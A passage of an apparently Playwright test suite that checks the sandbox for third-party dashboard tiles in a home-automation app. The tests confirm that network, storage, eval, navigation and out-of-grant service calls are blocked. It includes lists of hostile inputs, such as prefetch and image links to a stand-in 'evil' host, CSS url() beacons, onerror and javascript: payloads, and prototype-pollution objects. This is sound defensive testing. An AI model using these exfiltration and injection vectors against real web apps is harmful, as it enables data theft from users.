      if (name === 'style' && node.className === 'hf-bar__fill' && /^width: [0-9.]+%;$/.test(value)) continue;
      if (!attributes.includes(name) && !name.startsWith('aria-')) found.push(`${node.tagName}[${name}]`);
    }
  }
  // And outside the card: nothing was added to the page at all.
  found.push(...[...document.head.children].filter((node) => !['META', 'STYLE'].includes(node.tagName)).map((node) => `head <${node.tagName}>`));
  found.push(...[...document.body.children].filter((node) => node.id !== 'tile' && node.tagName !== 'SCRIPT').map((node) => `body <${node.tagName}>`));
  return found;
});

test('every node a tile may draw is drawn by Homeframe, and its controls come back as events', async ({ page }) => {
  await open(page, 'gallery');
  const frame = tileFrame(page);
  await expect(frame.locator('.hf-text.size-l')).toHaveText('Level 40');
  await expect(frame.locator('.hf-icon')).toHaveCount(2);
  await expect(frame.locator('.hf-bar[role=meter]')).toHaveAttribute('aria-valuenow', '40');
  await expect(frame.locator('.hf-gauge__text')).toHaveText('40%');
  // A toggle says what the tile said; a press asks, and the tile's next tree answers.
  const toggle = frame.getByRole('switch', { name: 'Power' });
  await expect(toggle).toHaveAttribute('aria-checked', 'false');
  await toggle.click();
  await expect(frame.getByRole('switch', { name: 'Power' })).toHaveAttribute('aria-checked', 'true');
  // A slider's value comes back as a number.
  await frame.getByRole('slider', { name: 'Level' }).fill('75');
  await expect(frame.locator('.hf-text.size-l')).toHaveText('Level 75');
  await expect(frame.locator('.hf-gauge__text')).toHaveText('75%');
  await frame.locator('.hf-button').click();
  await expect(frame.locator('.hf-text.size-l')).toHaveText('Level 0');
  expect(await strangers(await innerFrame(page))).toEqual([]);
  expect(await stoppedOf(page)).toBeNull();
});

/* --- a hostile tile, where it runs: a worker ------------------------------------ */

test('a hostile tile has no page: nothing of the board, no cookies or storage, no network, only its own entities', async ({ page }) => {
  await open(page, 'hostile');
  const out = await reportOf(tileFrame(page), (report) => report.calls === 'answered');
  const note = JSON.stringify(out, null, 1);

  // No page of its own, and no window to name: not the frame's, not the board's.
  for (const name of ['document', 'window', 'parent', 'top', 'frames', 'localStorage', 'sessionStorage', 'alert', 'open', 'history',
    'Image', 'Audio', 'HTMLElement', 'DOMParser', 'XMLSerializer', 'RTCPeerConnection', 'SharedWorker',
    // The tablet app's own bridge (Personal.kt): never in a worker.
    'HomeframeApp']) {
    expect(out[`has-${name}`], name).toBe('undefined');
  }
  for (const name of ['sendBeacon', 'clipboard', 'mediaDevices', 'geolocation']) {
    expect(out[`navigator-${name}`], name).toBe('undefined');
  }
  // An opaque origin, an address that is only its own code, and nowhere to send it.
  expect(out.origin).toBe('null');
  expect(out.location).toMatch(/^blob:/);
  expect(out.locationAssign).not.toMatch(/GOT:http/);
  expect(out.locationHref).not.toMatch(/GOT:http/);
  // No code from strings.
  expect(out.evalString).toMatch(/^BLOCKED:/);
  expect(out.newFunction).toMatch(/^BLOCKED:/);
  expect(out.timer).toBe('undefined');
  // No network by any door, no worker of its own, no storage, no way to end itself quietly.
  for (const name of ['fetch', 'xhr', 'webSocket', 'eventSource', 'importScripts', 'worker', 'indexedDB', 'caches', 'broadcast', 'close']) {
    expect(out[name], `${name} ${note}`).toMatch(/^BLOCKED:/);
  }
  expect(out.apiFrozen).toBe('GOT:function');
  expect(leaks()).toEqual([]);
  expect(new URL(page.url()).pathname).toBe('/board');
  await expect(page.locator('#secret')).toHaveText('board-dom-secret');

  // Only the entities it was given, by the names its manifest gave them, and
  // of those only the attributes it declared.
  expect(out.entitiesGiven).toBe('lamp,value');
  expect(out.contextKeys).toBe('api,dark,entities,locale,size,tile');
  expect(out.lock).toBe('null');
  expect(out.byEntityId).toBe('null');
  expect(out.valueSeen).toContain('21.5');
  expect(out.valueSeen).not.toContain('attribute-not-declared');
  expect(JSON.stringify(out)).not.toContain('undeclared-entity-secret');
  expect(JSON.stringify(out)).not.toContain('sensor.outdoor_temperature');
  expect(JSON.stringify(out)).not.toContain('board-');

  // Calls: everything outside the grant is refused; the one inside it is made.
  for (const name of ['undeclaredSlot', 'undeclaredAction', 'otherDomain', 'smuggledEntity']) {
    expect(out[name], name).toBe('REFUSED:not_allowed');
  }
  expect(out.allowed).toBe('DONE');
  const calls = await page.evaluate(() => window.__tile.calls);
  // The raw message that named the lock was read as a call on the lamp it was
  // given (its extra fields dropped); nothing was ever aimed at the lock.
  expect(calls.length).toBeGreaterThanOrEqual(1);
  for (const call of calls) {
    expect(call.options.target).toEqual({ entity_id: 'light.kitchen' });
    expect(call.options.customTile).toBe('t1');
    expect(JSON.stringify(call)).not.toContain('lock');
  }
  expect(await strangers(await innerFrame(page))).toEqual([]);
});

test('the worker inherits the frame\'s policy: with the API\'s own removals off, still no network, no imported code, no worker that has any', async ({ page, browserName }) => {
  await open(page, 'bare-network');
  const out = await reportOf(tileFrame(page), (report) => report.settled);
  const note = JSON.stringify(out, null, 1);
  await page.waitForTimeout(1000);
  // The measure: nothing arrived anywhere.
  expect(leaks(), note).toEqual([]);
  for (const name of ['evalString', 'newFunction', 'importRemote', 'importBlob', 'importData', 'fetch', 'fetchNoCors', 'fetchBoard',
    'xhr', 'webSocket', 'eventSource', 'beacon', 'nestedData', 'nestedRemote', 'indexedDB', 'storage', 'cookieStore',
    'fontFace', 'importDynamic', 'importDynamicData', 'importDynamicBlob', 'moduleWorker', 'webSocketStream', 'wasm',
    'locks', 'usb', 'hid', 'serial']) {
    expect(out[name], `${name} ${note}`).toMatch(/^BLOCKED:/);
  }
  // WebKit hands a worker of an opaque origin a cache, where Chromium and Firefox
  // refuse. It is the API's removal that takes it from a tile there (the hostile
  // tile's test, in every engine), and what it would hold is measured in the test
  // after this one: nothing from another tile, nothing from before the last load.
  expect(out.caches, `caches ${note}`).toMatch(browserName === 'webkit' ? /^(BLOCKED:|GOT:opened$)/ : /^BLOCKED:/);
  // A shared worker, where there is one, is under the policy too; no shared memory (so no fine clock).
  expect(out.sharedWorker, note).not.toMatch(/^GOT/);
  expect(out.sharedMemory, note).toMatch(/:false$|^BLOCKED/);
  expect(out.notification, note).not.toMatch(/^GOT:granted/);
  test.info().annotations.push({ type: 'what a worker is still offered', description: `gpu ${out.gpu}; notification ${out.notification}; shared worker ${out.sharedWorker}` });
  // A worker's own worker (from a blob, as its own was) may start: it is under
  // the same policy, and its request and its import went nowhere either.
  expect(out.nestedBlob, note).not.toMatch(/GOT:(GOT|IMPORTED)/);
  expect(out.webTransport, note).not.toMatch(/^PENDING/);
  expect(await stoppedOf(page)).toBeNull();
});

test('a cache a browser hands the worker holds nothing from the tile beside it and nothing from before the last load', async ({ page }) => {
  // With the API's removals off. Three loads: `open` makes two, each tile writing its own entry.
  await open(page, 'bare-cache', 'bare-cache');
  const kept = async () => [
    (await reportOf(tileFrame(page), (report) => report.settled)).kept,
    (await reportOf(otherFrame(page), (report) => report.settled)).kept,
  ];
  const second = await kept();
  await page.goto(`${base}/board?tile=bare-cache&also=bare-cache`);
  const third = await kept();
  for (const said of [...second, ...third]) {
    // Refused outright (Chromium, Firefox), or empty at the start and holding only what this tile put there.
    expect(said, JSON.stringify({ second, third })).toMatch(/^(BLOCKED:|GOT:0 before, 1 after$)/);
  }
  expect(leaks()).toEqual([]);
});

/* --- the card: a tree, and nothing that is not one ------------------------------- */

test('markup, addresses and styles in a tile\'s text are shown as the characters they are', async ({ page }) => {
  await open(page, 'markup');
  const frame = tileFrame(page);
  await expect(frame.locator('.hf-text').first()).toHaveText(/^<link rel="dns-prefetch"/);
  await expect(frame.locator('.hf-text', { hasText: 'javascript:alert(1)' })).toHaveCount(1);
  await expect(frame.locator('.hf-gauge__text')).toHaveText('<b>x</b>');
  await page.waitForTimeout(1500);
  // No link, anchor, image, meta, form, script, style or frame exists in the tile's page.
  expect(await strangers(await innerFrame(page))).toEqual([]);
  const tags = await (await innerFrame(page)).evaluate(() => [...new Set([...document.querySelectorAll('*')].map((node) => node.tagName))].sort());
  expect(tags).toEqual(['BODY', 'BUTTON', 'DIV', 'HEAD', 'HTML', 'INPUT', 'META', 'SCRIPT', 'SPAN', 'STYLE', 'path', 'svg']);
  expect(leaks()).toEqual([]);
  expect(await stoppedOf(page)).toBeNull();
  expect(new URL(page.url()).pathname).toBe('/board');
});

test('a tile that sends elements and fields that do not exist draws none of it and is stopped', async ({ page }) => {
  await open(page, 'smuggle');
  await expect.poll(() => stoppedOf(page)).toBe('protocol');
  await expect(page.locator('#card iframe')).toHaveCount(0);
  expect(leaks()).toEqual([]);
});

/**
 * The tree's rules, asked directly (assets/tree.js, loaded into a plain page):
 * every way a page reaches the network or runs code, written as a tree. None
 * of them is a tree. This is what "impossible by construction" rests on: the
 * renderer (assets/host.js) only ever sees what `check` returned.
 */
test('no tree can carry a hint, a link, an image, a style, a form, a frame or a script', async ({ page }) => {
  await page.goto(`${base}/plain`);
  await page.addScriptTag({ content: readFileSync(resolve(ROOT, 'backend/homeframe/tiles/assets/tree.js'), 'utf8') });
  const verdicts = await page.evaluate((evil) => {
    const check = (tree) => window.HomeframeTree.check(tree);
    const url = `${evil}/evil?tree`;
    const text = { type: 'text', text: 'x' };
    const cases = {
      // The reviewer's open holes, as nodes.
      'link dns-prefetch': { type: 'link', rel: 'dns-prefetch', href: url },
      'link preconnect': { type: 'link', rel: 'preconnect', href: url },
      'link prerender': { type: 'link', rel: 'prerender', href: url },
      'link stylesheet': { type: 'link', rel: 'stylesheet', href: url },
      'a ping': { type: 'a', href: url, ping: url, children: [text] },
      img: { type: 'img', src: url },
      image: { type: 'image', href: url },
      'meta refresh': { type: 'meta', 'http-equiv': 'refresh', content: `0;url=${url}` },
      form: { type: 'form', action: url, children: [text] },
      iframe: { type: 'iframe', src: url },
      script: { type: 'script', text: 'fetch(1)' },
      style: { type: 'style', text: `body{background:url(${url})}` },
      html: { type: 'html', html: '<img src=x>' },
      svg: { type: 'svg', children: [{ type: 'image', href: url }] },
      object: { type: 'object', data: url },
      video: { type: 'video', src: url },
      base: { type: 'base', href: url },
      // The same, as fields on nodes that do exist.
      'text href': { ...text, href: url },
      'text src': { ...text, src: url },
      'text style': { ...text, style: `background:url(${url})` },
      'text class': { ...text, class: 'x', className: 'x' },
      'text html': { ...text, html: '<b>x</b>' },
      'text innerHTML': { ...text, innerHTML: '<img src=x onerror=1>' },
      'text onclick': { ...text, onclick: 'fetch(1)' },
      'text ping': { ...text, ping: url },
      'text background': { ...text, background: url },
      'text attrs': { ...text, attrs: { href: url }, attributes: { style: 'x' } },
      'row style': { type: 'row', children: [text], style: { backgroundImage: `url(${url})` } },
      'button href': { type: 'button', id: 'a', label: 'x', href: url },
      'button formaction': { type: 'button', id: 'a', label: 'x', formaction: url },
      'button onpress': { type: 'button', id: 'a', label: 'x', onPress: 'fetch(1)' },
      'icon url': { type: 'icon', name: url },
      'icon src': { type: 'icon', name: 'bulb', src: url },
      'icon path': { type: 'icon', name: 'bulb', d: 'M0 0', path: 'M0 0' },
      'slider list': { type: 'slider', id: 'a', value: 1, list: 'x', name: 'x' },
      // A token is one of a few names, never free text.
      'tone color': { ...text, tone: 'red' },
      'tone url': { ...text, tone: `url(${url})` },
      'tone class': { ...text, tone: 'accent hf-evil' },
      'size css': { ...text, size: '99px' },
      'gap css': { type: 'row', children: [text], gap: '1px;background:url(x)' },
      'variant css': { type: 'button', id: 'a', label: 'x', variant: 'filled" onclick="x' },
      // Types and shapes.
      'text number': { type: 'text', text: 5 },
      'text object': { type: 'text', text: { toString: 'x' } },
      'text array': { type: 'text', text: ['x'] },
      'text long': { type: 'text', text: 'x'.repeat(161) },
      'label long': { type: 'button', id: 'a', label: 'x'.repeat(61) },
      'no text': { type: 'text' },
      'type object': { type: { toString: 'text' }, text: 'x' },
      'type proto': { type: '__proto__' },
      'type constructor': { type: 'constructor' },
      'type toString': { type: 'toString', text: 'x' },
      'own proto': JSON.parse('{"type":"text","text":"x","__proto__":{"href":"x"}}'),
      'not plain': Object.assign(Object.create({ href: url }), text),
      'a class': new (class Text { constructor() { this.type = 'text'; this.text = 'x'; } })(),
      array: [text],
      string: '<link rel=prerender href=x>',
      null: null,
      number: 5,
      'children object': { type: 'row', children: { 0: text, length: 1 } },
      'children string': { type: 'row', children: '<b>' },
      'child string': { type: 'row', children: ['<b>x</b>'] },
      'child null': { type: 'row', children: [null] },
      'bool string': { type: 'toggle', id: 'a', on: 'true' },
      'number string': { type: 'bar', value: '5' },
      'number NaN': { type: 'bar', value: NaN },
      'number Infinity': { type: 'slider', id: 'a', value: 1, max: Infinity },
      'range backwards': { type: 'slider', id: 'a', value: 1, min: 5, max: 1 },
      'step zero': { type: 'slider', id: 'a', value: 1, step: 0 },
      // Ids.
      'id markup': { type: 'button', id: '<b>', label: 'x' },
      'id spaces': { type: 'button', id: 'a b', label: 'x' },
      'id long': { type: 'button', id: 'a'.repeat(33), label: 'x' },
      'id number': { type: 'button', id: 5, label: 'x' },
      'id twice': { type: 'row', children: [{ type: 'button', id: 'a', label: 'x' }, { type: 'toggle', id: 'a', on: true }] },
      'no id': { type: 'button', label: 'x' },
      'control in button': { type: 'button', id: 'a', children: [{ type: 'slider', id: 'b', value: 1 }] },
      'button in button, deep': { type: 'button', id: 'a', children: [{ type: 'row', children: [{ type: 'button', id: 'b', label: 'x' }] }] },
      // Size.
      'too wide': { type: 'row', children: Array.from({ length: 13 }, () => text) },
      'too many': { type: 'column', children: Array.from({ length: 6 }, () => ({ type: 'row', children: Array.from({ length: 12 }, () => text) })) },
    };
    let deep = text;
    for (let level = 0; level < 6; level += 1) deep = { type: 'column', children: [deep] };
    cases['too deep'] = deep;
    const cyclic = { type: 'row', children: [] };
    cyclic.children.push(cyclic);
    cases.cyclic = cyclic;
    const getter = { type: 'text' };
    Object.defineProperty(getter, 'text', { enumerable: true, get() { throw new Error('boom'); } });
    cases.getter = getter;
    const out = { refused: {}, accepted: [] };
    for (const [name, tree] of Object.entries(cases)) {
      const verdict = check(tree);
      if (verdict.ok) out.accepted.push(name);
      else out.refused[name] = verdict.why;
    }
    // And what is accepted is a copy with nothing but the known fields.
    const source = { type: 'column', gap: 's', children: [{ type: 'text', text: '<i>hi</i>', tone: 'accent' }, { type: 'slider', id: 'a', value: 500 }] };
    const good = check(source);
    source.children[0].text = 'changed after';
    out.good = good;
    out.polluted = {}.href;
    out.types = window.HomeframeTree.TYPES;
    return out;
  }, evilBase);
  expect(verdicts.accepted).toEqual([]);
  expect(Object.keys(verdicts.refused).length).toBeGreaterThan(75);
  for (const why of Object.values(verdicts.refused)) expect(typeof why).toBe('string');
  expect(verdicts.refused['link dns-prefetch']).toBe('unknown node type');
  expect(verdicts.refused['text href']).toBe('text has no field href');
  expect(verdicts.good).toEqual({
    ok: true,
    tree: { type: 'column', gap: 's', children: [{ type: 'text', text: '<i>hi</i>', tone: 'accent' }, { type: 'slider', id: 'a', value: 100, min: 0, max: 100 }] },
  });
  expect(verdicts.polluted).toBeUndefined();
  // The whole list of what exists: nine things, none of which loads anything.
  expect(verdicts.types).toEqual(['text', 'row', 'column', 'icon', 'bar', 'gauge', 'button', 'toggle', 'slider']);
  expect(leaks()).toEqual([]);
});

/* --- the budget and the watchdog ---------------------------------------------- */

test('a tile that floods the board with calls is stopped', async ({ page }) => {
  await open(page, 'flood');
  await expect.poll(() => stoppedOf(page)).toBe('flood');
  await expect(page.locator('#card iframe')).toHaveCount(0);
  // Of five hundred calls, no more than the call budget ever reached the house.
  expect((await page.evaluate(() => window.__tile.calls)).length).toBeLessThanOrEqual(10);
});

test('a tile that redraws without end is stopped by its frame, and the board never hears the noise', async ({ page }) => {
  await open(page, 'flood-render', 'good');
  await expect.poll(() => stoppedOf(page)).toBe('flood');
  await expect(page.locator('#card iframe')).toHaveCount(0);
  expect(await beatsIn(page, 1000)).toBeGreaterThan(10);
  expect(await page.evaluate(() => window.__other.stopped)).toBeNull();
});

for (const tile of ['spin', 'spin-first', 'spin-shout']) {
  test(`a tile in a loop that never yields is terminated, and the board never misses a beat: ${tile}`, async ({ page }) => {
    await open(page, tile, 'good');
    await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('other-tile-secret');
    if (tile === 'spin') await expect(tileFrame(page).locator('.hf-text')).toHaveText('spinning');
    // While it spins: the board's own thread keeps its time (20 beats a second).
    expect(await beatsIn(page, 1500)).toBeGreaterThan(15);
    await expect.poll(() => stoppedOf(page), { timeout: 15000 }).toMatch(/^(unresponsive|flood)$/);
    await expect(page.locator('#card iframe')).toHaveCount(0);
    expect(await beatsIn(page, 1000)).toBeGreaterThan(10);
    // The tile beside it never noticed, and still answers a press.
    expect(await page.evaluate(() => window.__other.stopped)).toBeNull();
    await page.evaluate(() => window.__other.bridge.states({ ...window.__other.states, 'sensor.other_tiles_secret': { state: 'still-here', attributes: {} } }));
    await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('still-here');
  });
}

for (const tile of ['patient', 'grow']) {
  test(`a tile that keeps its thread busy is terminated inside the busy budget, and the board takes a press before and after: ${tile}`, async ({ page }) => {
    // patient: busy for a second, a yield, for ever (it answers every beat, late). grow: the same, taking memory as it goes.
    await open(page, tile, 'good');
    await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('other-tile-secret');
    // While it runs: the board's own thread keeps its time, and a press on the board lands.
    await page.locator('#board-button').click();
    expect(await page.evaluate(() => window.__presses)).toBe(1);
    expect(await beatsIn(page, 1000)).toBeGreaterThan(10);
    const started = Date.now();
    await expect.poll(() => stoppedOf(page), { timeout: 20000, intervals: [100] }).toBe('unresponsive');
    // More than half of five seconds spent busy: ended within a few seconds, not when the page dies.
    expect(Date.now() - started).toBeLessThan(12000);
    await expect(page.locator('#card iframe')).toHaveCount(0);
    await page.locator('#board-button').click();
    expect(await page.evaluate(() => window.__presses)).toBe(2);
    expect(await beatsIn(page, 1000)).toBeGreaterThan(10);
    // The tile beside it never noticed, and still draws what it is told.
    expect(await page.evaluate(() => window.__other.stopped)).toBeNull();
    await page.evaluate(() => window.__other.bridge.states({ ...window.__other.states, 'sensor.other_tiles_secret': { state: 'still-here', attributes: {} } }));
    await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('still-here');
  });
}

test('LIMIT: a tile that is busy in turns of a fiftieth of a second keeps a processor busy and is not stopped; the board and the tile beside it do not notice', async ({ page }) => {
  // docs/CUSTOM-TILES.md, "What is not covered": seen from outside, a thread that yields this often looks idle.
  await open(page, 'sly', 'good');
  await expect(tileFrame(page).locator('.hf-text')).toHaveText('sly');
  await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('other-tile-secret');
  expect(await beatsIn(page, 8000)).toBeGreaterThan(120);
  expect(await stoppedOf(page)).toBeNull();
  await page.locator('#board-button').click();
  expect(await page.evaluate(() => window.__presses)).toBe(1);
  await page.evaluate(() => window.__other.bridge.states({ ...window.__other.states, 'sensor.other_tiles_secret': { state: 'still-here', attributes: {} } }));
  await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('still-here');
});

test('a tile that keeps to the API is never taken for a busy one: twenty seconds of state changes', async ({ page }) => {
  await open(page, 'good', 'good');
  await expect(tileFrame(page).locator('.hf-text.size-xl')).toHaveText('21.5 °C');
  for (let round = 0; round < 20; round += 1) {
    await page.evaluate((n) => window.__bridge.states({ ...window.__tile.states, 'sensor.outdoor_temperature': { state: String(n), attributes: { unit_of_measurement: '°C' } } }), round);
    await page.waitForTimeout(1000);
  }
  await expect(tileFrame(page).locator('.hf-text.size-xl')).toHaveText('19 °C');
  expect(await stoppedOf(page)).toBeNull();
  expect(await page.evaluate(() => window.__other.stopped)).toBeNull();
});

test('ports, buffers and a canvas riding on a tile\'s messages go no further than the keeper', async ({ page }) => {
  await open(page, 'stowaway');
  // Nobody ever answered on a port the tile sent: nothing past the keeper held one.
  await expect(tileFrame(page).locator('.hf-text')).toHaveText('ports answered: 0');
  const state = await page.evaluate(() => ({ calls: window.__tile.calls, stopped: window.__tile.stopped }));
  expect(state.stopped).toBeNull();
  expect(state.calls).toEqual([{ domain: 'light', service: 'turn_on', options: { customTile: 't1', serviceData: { brightness_pct: 5 }, target: { entity_id: 'light.kitchen' } } }]);
  expect(JSON.stringify(state.calls).length).toBeLessThan(400);
});

test('messages of sixteen megabytes are dropped on the keeper\'s thread: the board keeps its time and the call arrives bare', async ({ page }) => {
  await open(page, 'heavy', 'good');
  await expect(tileFrame(page).locator('.hf-text')).toHaveText(/before|after/);
  expect(await beatsIn(page, 1500)).toBeGreaterThan(15);
  await expect(tileFrame(page).locator('.hf-text')).toHaveText('after', { timeout: 15000 });
  const state = await page.evaluate(() => ({ calls: window.__tile.calls, stopped: window.__tile.stopped, other: window.__other.stopped }));
  expect(state.stopped).toBeNull();
  expect(state.other).toBeNull();
  expect(state.calls.length).toBe(1);
  expect(JSON.stringify(state.calls).length).toBeLessThan(400);
});

for (const tile of ['hog-buffers', 'hog-heap']) {
  // Not part of CI: it takes memory until the browser or the kernel ends something.
  // HF_TILES_MEMORY=1 scripts/tiles-sandbox.sh runs it under a memory limit.
  test(`LIMIT: a tile that takes memory without end: ${tile}`, async ({ page }) => {
    test.skip(!process.env.HF_TILES_MEMORY, 'run by hand: HF_TILES_MEMORY=1 scripts/tiles-sandbox.sh');
    test.setTimeout(120000);
    let crashed = false;
    page.on('crash', () => { crashed = true; });
    await page.goto(`${base}/board?tile=${tile}&also=good`);
    const started = Date.now();
    let last = '';
    let stopped = null;
    while (!crashed && Date.now() - started < 60000) {
      try {
        await page.waitForTimeout(1000);
        stopped = await page.evaluate(() => window.__tile.stopped);
        last = stopped ? '(stopped)' : await tileFrame(page).locator('.hf-text').first().textContent({ timeout: 1000 });
      } catch { /* the page is gone or busy */ }
      if (stopped) break;
    }
    test.info().annotations.push({ type: 'memory', description: `${tile}: page crashed ${crashed}; stopped ${stopped}; last card "${last}"; after ${Math.round((Date.now() - started) / 1000)} s` });
    console.log(`MEMORY ${tile}: page crashed ${crashed}; stopped ${stopped}; last card "${last}"; after ${Math.round((Date.now() - started) / 1000)} s`);
  });
}

test('the frame ends a spinning worker itself, within its own budget, before the board\'s slower watchdog would', async ({ page }) => {
  await open(page, 'spin');
  await expect(tileFrame(page).locator('.hf-text')).toHaveText('spinning');
  const started = Date.now();
  await expect.poll(() => stoppedOf(page), { timeout: 15000, intervals: [100] }).toBe('unresponsive');
  // A beat unanswered for three seconds; the board's own ping would take 10 s.
  expect(Date.now() - started).toBeLessThan(7000);
});

test('messages built to confuse the frame and the bridge change nothing and reach nothing', async ({ page }) => {
  await open(page, 'confuse');
  // Three messages that are not the protocol and the tile is stopped (its frame goes with it).
  await expect.poll(() => stoppedOf(page)).toBe('protocol');
  const state = await page.evaluate(() => ({
    polluted: {}.polluted,
    calls: window.__tile.calls,
    stopped: window.__tile.stopped,
  }));
  expect(state.polluted).toBeUndefined();
  for (const call of state.calls) {
    expect(call.options.target).toEqual({ entity_id: 'light.kitchen' });
    expect(Object.keys(call.options.serviceData).every((key) => key === 'brightness_pct')).toBe(true);
    expect(JSON.stringify(call)).not.toContain('lock');
  }
  // What was well formed and outside the grant was answered, not made.
  expect(state.calls.length).toBeLessThanOrEqual(1);
});

test('the frame address opened by hand is still sandboxed, and runs no tile', async ({ page }) => {
  await open(page, 'good');
  // The policy's own `sandbox` directive: an opaque origin without any frame
  // attribute. With no board to hand it a port, the tile's worker never starts.
  await page.goto(`${base}/frame/hostile`);
  await page.waitForTimeout(1500);
  expect(await page.evaluate(() => { try { return document.cookie; } catch (error) { return `BLOCKED:${error.name}`; } })).toMatch(/^BLOCKED:/);
  expect(await page.evaluate(() => { try { return localStorage.length; } catch (error) { return `BLOCKED:${error.name}`; } })).toMatch(/^BLOCKED:/);
  await expect(page.frameLocator('#hf-tile').locator('#tile')).toBeEmpty();
  expect(leaks()).toEqual([]);
});

/* --- behind the renderer ------------------------------------------------------
 * No tile can run anything below: a tile has no page. These are the layers a
 * tile would still face if Homeframe's own renderer were subverted, held by
 * running a page's worth of attempts *inside the tile's frame* from the test.
 */

/**
 * In the tablet app's WebView: an object an app adds with `addJavascriptInterface`
 * is put in every frame, a sandboxed one too. Someone's own app (PersonalActivity)
 * gives its board a way to open the app's settings (`HomeframeApp`), since #269 as a
 * web message listener scoped to the server's origin: the board has it, the tile's
 * frames (an opaque origin) must not, nor any other of the app's objects. A room's
 * screen (KioskActivity) has none anywhere.
 */
test('in the tablet app\'s WebView, behind the renderer: none of the app\'s own objects is in a tile\'s frames', async ({ page }) => {
  test.skip(!ANDROID, 'only the tablet app adds objects to its WebView (HF_TILES_ANDROID)');
  await open(page, 'good');
  const outer = await (await page.locator('#card iframe').elementHandle()).contentFrame();
  const inner = await innerFrame(page);
  // What a plain page has: anything more in a frame was put there by the app.
  const plain = await page.evaluate(() => new Promise((done) => {
    const probe = document.createElement('iframe');
    probe.src = '/plain';
    probe.onload = () => { done(Object.getOwnPropertyNames(probe.contentWindow)); probe.remove(); };
    document.body.appendChild(probe);
  }));
  for (const [name, frame] of [['relay', outer], ['tile', inner]]) {
    const own = await frame.evaluate(() => Object.getOwnPropertyNames(window));
    const extra = own.filter((key) => !plain.includes(key) && !/^(__|hf)/.test(key));
    expect(await frame.evaluate(() => typeof window.HomeframeApp), name).toBe('undefined');
    test.info().annotations.push({ type: `${name} frame's own names beyond a plain page`, description: extra.join(', ') || 'none' });
  }
  // The board itself: the listener in someone's own app (the bridge is scoped, not gone), nothing on a wall.
  expect(await page.evaluate(() => typeof window.HomeframeApp?.postMessage))
    .toBe(ANDROID_USE === 'personal' ? 'function' : 'undefined');
  expect(leaks()).toEqual([]);
});

test('behind the renderer: the frame\'s page reaches nothing of the board, its cookies, its storage or the network', async ({ page, browserName }) => {
  await open(page, 'good');
  const frame = await inside(page, INSIDE.hostile);
  const report = frame.locator('#report');
  await expect(report).toContainText('"pending":0', { timeout: 20000 });
  const out = JSON.parse(await report.textContent());
  expect(out.origin).toBe('null');
  for (const name of ['localStorage', 'sessionStorage', 'indexedDB']) {
    expect(out[name], name).toMatch(/^BLOCKED:/);
  }
  // WebKit answers a sandboxed page's `document.cookie` with an empty string and
  // drops what is written to it, where Chromium and Firefox throw: nothing read,
  // nothing kept, and nothing of it at the server or in the board's own cookies.
  for (const name of ['cookie', 'cookieWrite']) {
    expect(out[name], name).toMatch(browserName === 'webkit' ? /^(BLOCKED:|GOT:$)/ : /^BLOCKED:/);
  }
  expect(await page.evaluate(() => document.cookie)).not.toContain('inside=');
  for (const name of ['parentDocument', 'parentParentDocument', 'topDocument', 'topStorage', 'topCookie', 'topBridge']) {
    expect(out[name], name).toMatch(/^BLOCKED:/);
  }
  expect(out.topNavigate).toMatch(/^BLOCKED:/);
  expect(out.popup).toMatch(/^BLOCKED:/);
  expect(out.evalString).toMatch(/^BLOCKED:/);
  expect(out.newFunction).toMatch(/^BLOCKED:/);
  expect(out.fetch).toBe('BLOCKED');
  expect(out.xhr).toBe('BLOCKED');
  expect(out.image).toBe('BLOCKED');
  expect(out.script).toBe('BLOCKED');
  // Scripts and styles by hash: nothing added to the page runs or applies.
  expect(out.inlineScript).toBe('undefined');
  expect(out.inlineStyle).toBe('none');
  expect(out.styleAttribute).toBe('none');
  expect(leaks()).toEqual([]);
  expect(new URL(page.url()).pathname).toBe('/board');
  await expect(page.locator('#secret')).toHaveText('board-dom-secret');
  // And the next request to the board's server carries no cookie the frame's page wrote.
  await page.reload();
  expect(hits.filter((hit) => hit.cookie.includes('inside='))).toEqual([]);
});

/**
 * What WebKit answers in its own way, each run alone in the tests after this
 * one (in every engine) so that the rest of the list can be read there too.
 */
const ALONE = ['anchor_blank', 'anchorPing', 'download'];

test('behind the renderer: no way out through other windows, links, forms, hints, workers or the device', async ({ page, context, browserName }) => {
  const pages = [];
  context.on('page', (opened) => pages.push(opened));
  let downloads = 0;
  page.on('download', () => { downloads += 1; });
  let dialogs = 0;
  page.on('dialog', (dialog) => { dialogs += 1; dialog.dismiss().catch(() => {}); });
  await open(page, 'good', 'good');
  await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('other-tile-secret');
  const frame = await inside(page, INSIDE.escape.replace('__LEFT_OUT__', JSON.stringify(browserName === 'webkit' ? ALONE : [])));
  const report = frame.locator('#report');
  await expect(report).toContainText('"settled":true', { timeout: 20000 });
  const out = JSON.parse(await report.textContent());
  // Whatever each attempt said of itself, this is the measure: nothing arrived anywhere.
  await page.waitForTimeout(1500);
  expect(leaks(), JSON.stringify(out, null, 1)).toEqual([]);
  // The board and both frames are where they were, and no window was opened.
  expect(new URL(page.url()).pathname).toBe('/board');
  expect(page.frames().map((each) => each.url()).filter((url) => url.includes('/evil'))).toEqual([]);
  await expect(otherFrame(page).locator('.hf-text.size-xl')).toHaveText('other-tile-secret');
  expect(pages).toEqual([]);
  expect(downloads).toBe(0);
  expect(dialogs).toBe(0);
  // The other tile's page is out of reach.
  expect(out.siblingDocument).toMatch(/^BLOCKED:/);
  expect(out.siblingGlobal).toMatch(/^BLOCKED:/);
  expect(JSON.stringify(out)).not.toContain('other-tile-secret');
  // No script but the three the policy names by hash ran: not an inline
  // handler, not a frame's own script, not a javascript: or data: address.
  expect(out.inline).toBe('undefined');
  expect(out.srcdoc).toBe('undefined');
  expect(out.jsurl).toBe('undefined');
  expect(out.dataFrameRan).toBeUndefined();
  // The device's own features are not this frame's to ask for.
  for (const name of ['clipboardWrite', 'clipboardRead', 'camera', 'geolocation', 'notification', 'fullscreen', 'serviceWorker']) {
    expect(out[name], name).toMatch(/^BLOCKED:/);
  }
  // No window opened, no shared worker, and no peer connection at all.
  for (const name of ['openTop', 'openParent', 'openBlank', 'sharedWorker', 'webrtc']) {
    expect(out[name], name).toMatch(/^BLOCKED:/);
  }
  // Every other window it named refused to be sent anywhere.
